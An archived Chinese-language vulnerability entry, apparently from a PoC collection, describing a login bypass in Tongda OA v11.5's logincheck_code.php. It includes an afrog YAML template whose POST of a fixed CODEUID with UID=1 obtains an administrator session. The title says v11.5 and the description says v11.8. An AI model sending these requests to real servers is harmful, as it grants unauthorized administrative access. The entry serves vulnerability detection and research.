---
title: 'tongda-v11-session-disclosure-login-bypass: 通达OA v11.5 logincheck_code.php 登陆绕过漏洞'
cve: ''
severity: 高危
type: ''
vendor: 通达
product: 通达OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-v11-session-disclosure-login-bypass.yaml
biupoc_url: https://poc.biu.life/ti/GjI2U1ONUbMeRyeMIHz5SlBuroQC4n8fofRa95qZGv8afSZKLDt823TYbe93Xh3BpcwDv_eQpgNXbT0NiUW3n8ymP-ZO2RhFZJvXa_XC6CJLtzpa51LL-SQywd-t9Q0LGQCuS8umJnF6Uua2OflZzGT8kFJ3w1I
references:
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20logincheck_code.php%20%E7%99%BB%E9%99%86%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.html
- https://l3yx.github.io/2020/04/27/%E9%80%9A%E8%BE%BEOA-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v11.5-login_code.php-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95.md
- https://blog.csdn.net/dust_hk/article/details/105751334
- https://github.com/NS-Sp4ce/TongDaOA-Fake-User
- https://www.cnblogs.com/BOHB-yunying/p/12833848.html
- https://zhuanlan.zhihu.com/p/136553411
- https://cloud.tencent.com/developer/article/2118362
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E9%80%9A%E8%BE%BEoa/%E9%80%9A%E8%BE%BEOA%20%3C%2011.5.200417%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
- https://github.com/myh0st/scripts/blob/master/tongda-v11-session-disclosure-login-bypass.py
---

# tongda-v11-session-disclosure-login-bypass: 通达OA v11.5 logincheck_code.php 登陆绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GjI2U1ONUbMeRyeMIHz5SlBuroQC4n8fofRa95qZGv8afSZKLDt823TYbe93Xh3BpcwDv_eQpgNXbT0NiUW3n8ymP-ZO2RhFZJvXa_XC6CJLtzpa51LL-SQywd-t9Q0LGQCuS8umJnF6Uua2OflZzGT8kFJ3w1I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：通达OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

通达OA v11.8 logincheck_code.php存在登陆绕过漏洞，通过漏洞攻击者可以登陆系统管理员后台app="TDXK-通达OA"

## PoC

```yaml
id: tongda-v11-session-disclosure-login-bypass

info:
  name: 通达OA v11.5 logincheck_code.php 登陆绕过漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |
    通达OA v11.8 logincheck_code.php存在登陆绕过漏洞，通过漏洞攻击者可以登陆系统管理员后台
    app="TDXK-通达OA"
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20logincheck_code.php%20%E7%99%BB%E9%99%86%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: GET
      path: /general/login_code.php
    expression: response.status == 200 && response.headers["content-type"].contains("image/png")
  r1:
    request:
      method: POST
      path: /logincheck_code.php
      body: |
        CODEUID=%7BD384F12E-A758-F44F-8A37-20E2568306A7%7D&UID=1
    expression: response.status == 200 && response.body.bcontains(b'"status":')  && response.body.bcontains(b'"msg":') && response.body.bcontains(b'"url":') && response.body.bcontains(b'index.php?isIE=0')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_tongda-v11-session-disclosure-login-bypass-通达oa-v11-5-logincheck-code-php-登陆绕过漏洞.yaml`](../../pocs/2025/2025_tongda-v11-session-disclosure-login-bypass-通达oa-v11-5-logincheck-code-php-登陆绕过漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tongda-v11-session-disclosure-login-bypass.yaml
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.5%20logincheck_code.php%20%E7%99%BB%E9%99%86%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.html
- https://l3yx.github.io/2020/04/27/%E9%80%9A%E8%BE%BEOA-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v11.5-login_code.php-%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95.md
- https://blog.csdn.net/dust_hk/article/details/105751334
- https://github.com/NS-Sp4ce/TongDaOA-Fake-User
- https://www.cnblogs.com/BOHB-yunying/p/12833848.html
- https://zhuanlan.zhihu.com/p/136553411
- https://cloud.tencent.com/developer/article/2118362
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E9%80%9A%E8%BE%BEoa/%E9%80%9A%E8%BE%BEOA%20%3C%2011.5.200417%20%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E7%99%BB%E5%BD%95%E6%BC%8F%E6%B4%9E/
- https://github.com/myh0st/scripts/blob/master/tongda-v11-session-disclosure-login-bypass.py
